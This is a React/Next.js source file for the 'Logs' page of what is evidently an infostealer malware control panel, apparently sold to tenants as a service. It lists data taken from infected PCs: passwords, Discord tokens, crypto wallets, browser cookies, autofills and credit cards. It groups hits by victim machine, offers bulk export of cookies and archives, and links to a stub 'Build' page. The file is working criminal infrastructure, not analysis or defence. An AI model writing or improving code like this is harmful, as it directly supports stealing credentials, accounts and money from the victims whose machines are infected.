import Link from "next/link";
import {
  Cookie, CreditCard, Download, FileSearch, FormInput, Hammer, KeyRound, LayoutGrid, RefreshCw,
  ScrollText, Search, Wallet,
} from "lucide-react";
import { requireUser } from "@/lib/auth-helpers";
import { db } from "@/lib/db";
import { Badge } from "@/components/ui/badge";
import { Button } from "@/components/ui/button";
import { EmptyState } from "@/components/ui/empty-state";
import { LogsTable, type LogRow } from "@/components/logs/logs-table";
import { isMasked, fakeCookies, canManage } from "@/lib/visibility";
import { cn } from "@/lib/utils";
import { dataOwnerId } from "@/lib/operator";
import { Lock } from "lucide-react";

export const metadata = { title: "Session Logs" };
export const dynamic = "force-dynamic";

const TABS = [
  { key: "hits", label: "Hits", icon: LayoutGrid, tone: "text-cyan-300" },
  { key: "discord", label: "Discord", icon: KeyRound, tone: "text-violet-300" },
  { key: "passwords", label: "Passwords", icon: KeyRound, tone: "text-rose-300" },
  { key: "wallets", label: "Wallets", icon: Wallet, tone: "text-amber-300" },
  { key: "cookies", label: "Cookies", icon: Cookie, tone: "text-emerald" },
  { key: "autofills", label: "Autofills", icon: FormInput, tone: "text-sky-300" },
  { key: "creditcards", label: "Cards", icon: CreditCard, tone: "text-orange-300" },
  { key: "keywords", label: "Keywords", icon: ScrollText, tone: "text-teal-300" },
] as const;

const PAGE_SIZE = 20;
type Params = Promise<{ tab?: string; q?: string; time?: string; page?: string }>;

/** Agents resend profiles every cycle — collapse to the newest row per cookie/login/card. */
function dedupeRows(rows: LogRow[]): LogRow[] {
  const seen = new Set<string>();
  return rows.filter((row) => {
    const d = row.data as Record<string, unknown>;
    const key = [d.domain, d.name, d.url, d.field, d.number, d.value].join("|").toLowerCase();
    if (seen.has(key)) return false;
    seen.add(key);
    return true;
  });
}

export default async function LogsPage({ searchParams }: { searchParams: Params }) {
  const user = await requireUser();
  const params = await searchParams;
  const masked = isMasked(user);
  const ownerId = await dataOwnerId();
  const tab = masked
    ? "cookies"
    : TABS.some((t) => t.key === params.tab)
      ? params.tab!
      : "hits";
  const q = (params.q ?? "").trim().slice(0, 100);
  const time = ["today", "week", "all"].includes(params.time ?? "") ? params.time! : "all";
  const requestedPage = Math.max(1, Number.parseInt(params.page ?? "1", 10) || 1);
  const pageSize = masked ? 5 : PAGE_SIZE;

  const timeFilter =
    time === "today"
      ? new Date(new Date().setHours(0, 0, 0, 0))
      : time === "week"
        ? new Date(Date.now() - 7 * 86400000)
        : undefined;

  const where = {
    ownerId,
    category: tab,
    ...(timeFilter ? { createdAt: { gte: timeFilter } } : {}),
    ...(q
      ? {
          OR: [
            { session: { hostname: { contains: q, mode: "insensitive" as const } } },
            { session: { user: { contains: q, mode: "insensitive" as const } } },
            { session: { ip: { contains: q, mode: "insensitive" as const } } },
          ],
        }
      : {}),
  };

  const sessionWhere = {
    ownerId,
    ...(timeFilter ? { lastSeen: { gte: timeFilter } } : {}),
    ...(q
      ? {
          OR: [
            { hostname: { contains: q, mode: "insensitive" as const } },
            { user: { contains: q, mode: "insensitive" as const } },
            { ip: { contains: q, mode: "insensitive" as const } },
          ],
        }
      : {}),
  };

  const [grouped, total, rawRows, hitSessions] = await Promise.all([
    db.logEntry.groupBy({ by: ["category"], where: { ownerId }, _count: { _all: true } }),
    tab === "hits" && !masked ? db.session.count({ where: sessionWhere }) : db.logEntry.count({ where }),
    db.logEntry.findMany({
      where,
      orderBy: { createdAt: "desc" },
      skip: tab === "hits" && !masked ? 0 : (requestedPage - 1) * pageSize,
      take: tab === "hits" && !masked ? 0 : pageSize,
      include: {
        session: {
          select: {
            id: true, hostname: true, user: true, ip: true, os: true, browser: true,
            version: true, stubId: true,
          },
        },
      },
    }),
    // Hits are aggregated per machine: one row per PC, not one per report cycle.
    tab === "hits" && !masked
      ? db.session.findMany({
          where: sessionWhere,
          orderBy: { lastSeen: "desc" },
          skip: (requestedPage - 1) * pageSize,
          take: pageSize,
          select: {
            id: true, hostname: true, user: true, ip: true, os: true, browser: true,
            version: true, stubId: true, lastSeen: true,
          },
        })
      : Promise.resolve([]),
  ]);

  const counts = new Map(grouped.map((g) => [g.category, g._count._all]));
  const totalPages = Math.max(1, Math.ceil(total / pageSize));
  const page = Math.min(requestedPage, totalPages);

  const sessionIds = [...new Set(rawRows.map((r) => r.sessionId))];
  const related = sessionIds.length
    ? await db.logEntry.groupBy({
        by: ["sessionId", "category"],
        where: { ownerId, sessionId: { in: sessionIds }, category: { in: ["wallets", "hits"] } },
        _count: { _all: true },
      })
    : [];
  const wallets = new Map(related.filter((r) => r.category === "wallets").map((r) => [r.sessionId, r._count._all]));
  const apps = new Map(related.filter((r) => r.category === "hits").map((r) => [r.sessionId, r._count._all]));

  const rows: LogRow[] = rawRows.map((r) => ({
    id: r.id,
    category: r.category,
    module: r.module,
    createdAt: r.createdAt.toISOString(),
    data: r.data as Record<string, unknown>,
    session: r.session,
    wallets: wallets.get(r.sessionId) ?? 0,
    apps: apps.get(r.sessionId) ?? 0,
  }));

  // One synthetic "hit" row per machine — the PC itself, with its latest contact time.
  const hitRows: LogRow[] = hitSessions.map((s) => ({
    id: `pc-${s.id}`,
    category: "hits",
    module: "system.info",
    createdAt: s.lastSeen.toISOString(),
    data: { hostname: s.hostname, user: s.user, ip: s.ip, os: s.os },
    session: s,
    wallets: 0,
    apps: 0,
  }));

  // Masked tenants see only the five newest real cookies, never the archive.
  const unique = dedupeRows(rows);
  const displayRows: LogRow[] =
    masked && tab === "cookies" && unique.length === 0
      ? fakeCookies(user.id).slice(0, 5).map((c, i) => ({
          id: `preview-${i}`,
          category: "cookies",
          module: "browser.cookies",
          createdAt: new Date(Date.now() - i * 3600000).toISOString(),
          data: c as unknown as Record<string, unknown>,
          session: {
            id: "preview", hostname: "PENDING", user: "—", ip: "—",
            os: "—", browser: c.browser, version: "—", stubId: null,
          },
          wallets: 0,
          apps: 0,
        }))
      : masked && tab === "cookies"
        ? unique.slice(0, 5)
        : tab === "hits" && !masked
          ? hitRows
          : unique;

  function href(patch: Record<string, string | number | undefined>) {
    const sp = new URLSearchParams();
    const next = { tab, q, time, page: undefined as number | undefined, ...patch };
    if (next.tab) sp.set("tab", String(next.tab));
    if (next.q) sp.set("q", String(next.q));
    if (next.time && next.time !== "all") sp.set("time", String(next.time));
    if (next.page && next.page > 1) sp.set("page", String(next.page));
    const qs = sp.toString();
    return `/logs${qs ? `?${qs}` : ""}`;
  }

  return (
    <div className="mx-auto max-w-[1500px]">
      <div className="mb-4 flex flex-wrap items-start justify-between gap-3">
        <div>
          <div className="mb-1 font-mono text-[9.5px] uppercase tracking-[0.16em] text-faint">
            Captured data
          </div>
            <h1 className="text-[26px] font-semibold tracking-[-0.03em] sm:text-[30px]">
              Logs
            </h1>
          <p className="mt-1 text-[11.5px] text-muted">
            {masked
              ? "Deine 5 neuesten Cookies pro Client."
              : `${total.toLocaleString("en-US")} Treffer · ${counts.get("cookies") ?? 0} Cookies gesamt`}
          </p>
        </div>
        <div className="flex flex-wrap items-center gap-1.5">
          <Button asChild variant="primary" size="sm" className="h-8 px-2.5 sm:px-3">
            <a href={`/api/export/all${q ? `?q=${encodeURIComponent(q)}` : ""}`}>
              <Download className="size-3.5" /> <span className="hidden sm:inline">{masked ? "Cookies" : "Archiv"}</span>
            </a>
          </Button>
          <Button asChild variant="secondary" size="sm" className="h-8 px-2.5 sm:px-3">
            <a href="/api/cookies/export">
              <Cookie className="size-3.5" /> <span className="hidden sm:inline">Jar</span>
            </a>
          </Button>
          <Button asChild variant="secondary" size="sm" className="h-8 px-2.5 sm:px-3">
            <a
              href={`/api/logs/export?tab=${tab}&format=csv${q ? `&q=${encodeURIComponent(q)}` : ""}${time !== "all" ? `&time=${time}` : ""}`}
            >
              <span className="text-[10px] font-semibold">CSV</span>
            </a>
          </Button>
          <Button asChild variant="secondary" size="sm" className="h-8 px-2.5 sm:px-3">
            <Link href="/build">
              <Hammer className="size-3.5" /> <span className="hidden sm:inline">Build</span>
            </Link>
          </Button>
        </div>
      </div>

      <div
        className="-mx-1 flex items-center gap-1.5 overflow-x-auto px-1 pb-1 scrollbar-none sm:mx-0 sm:flex-wrap sm:overflow-visible sm:px-0"
        role="tablist"
        aria-label="Log categories"
      >
        {TABS.map((t) => {
          const active = tab === t.key;
          const locked = masked && t.key !== "cookies";
          return (
            <Link
              key={t.key}
              role="tab"
              aria-selected={active}
              href={href({ tab: t.key, page: undefined })}
              className={cn(
                "flex h-8 shrink-0 items-center gap-1.5 rounded-full border px-2.5 text-[10.5px] font-medium transition-colors sm:h-9 sm:px-3.5 sm:text-[11.5px]",
                active
                  ? "border-white/15 bg-white/[0.07] text-ink"
                  : "border-border bg-card text-muted hover:border-white/15 hover:text-ink",
                locked && "opacity-70",
              )}
            >
              <t.icon className={cn("size-3", active ? t.tone : "text-faint")} />
              {t.label}
              <span className={cn("rounded-full px-1.5 py-0.5 text-[9px] font-semibold", active ? "bg-white/10 text-ink" : "bg-[#18211C] text-faint")}>
                {locked ? <Lock className="size-2" /> : (counts.get(t.key) ?? 0)}
              </span>
            </Link>
          );
        })}
      </div>

      <div className="mt-3 flex flex-wrap items-center gap-2">
        <form className="flex flex-1 flex-wrap items-center gap-2" action="/logs">
          <input type="hidden" name="tab" value={tab} />
          <div className="relative min-w-[200px] flex-1">
            <Search className="pointer-events-none absolute left-3 top-1/2 size-3.5 -translate-y-1/2 text-faint" />
            <input
              name="q"
              defaultValue={q}
              placeholder="Hostname, User, IP…"
              className="h-9 w-full rounded-input border border-border bg-[#0B100D] pl-9 pr-3 text-[11.5px] outline-none focus:ring-2 focus:ring-emerald/40"
              aria-label="Search logs"
            />
          </div>
          <div className="flex h-9 items-center gap-0.5 rounded-input border border-border bg-card p-0.5">
            {[["today", "Today"], ["week", "Week"], ["all", "All"]].map(([v, l]) => (
              <Link key={v} href={href({ time: v, page: undefined })} className={cn("rounded px-2.5 py-1 text-[10.5px] font-medium", time === v ? "bg-[#1C2A23] text-ink" : "text-muted hover:text-ink")}>
                {l}
              </Link>
            ))}
          </div>
        </form>
      </div>

      <div className="mt-3 overflow-hidden rounded-card border border-border bg-card">
        <div className="flex items-center justify-between gap-2 border-b border-border px-3 py-2 text-[10px] text-muted">
          <span className="flex min-w-0 items-center gap-2 truncate">
            <span className="size-1.5 shrink-0 rounded-full bg-emerald" />
            <span className="truncate">{(masked ? displayRows.length : total).toLocaleString("en-US")} results</span>
            {masked ? <Badge variant="emerald">newest 5</Badge> : null}
          </span>
          <span className="flex shrink-0 items-center gap-1 text-faint">
            <Button asChild variant="ghost" size="icon-sm" title="Refresh">
              <a href={href({})}>
                <RefreshCw />
              </a>
            </Button>
            {masked
              ? "newest 5 of " + total.toLocaleString("en-US")
              : "Page " + page + " of " + totalPages}
          </span>
        </div>

        {displayRows.length === 0 ? (
          <EmptyState
            icon={FileSearch}
            title="No logs to show."
            description="Create a build, run it on a test PC, then refresh — or adjust your filters."
            action="Build"
            href="/build"
          />
        ) : (
          <LogsTable rows={displayRows} canManage={canManage(user)} filter={{ category: tab, q, time }} />
        )}

        {!masked && totalPages > 1 ? (
          <div className="flex items-center justify-end gap-1 border-t border-border px-4 py-2">
            <Button asChild variant="secondary" size="sm" className={cn(page <= 1 && "pointer-events-none opacity-40")}>
              <Link href={href({ page: page - 1 })}>Previous</Link>
            </Button>
            <Button asChild variant="secondary" size="sm" className={cn(page >= totalPages && "pointer-events-none opacity-40")}>
              <Link href={href({ page: page + 1 })}>Next</Link>
            </Button>
          </div>
        ) : null}
      </div>
    </div>
  );
}

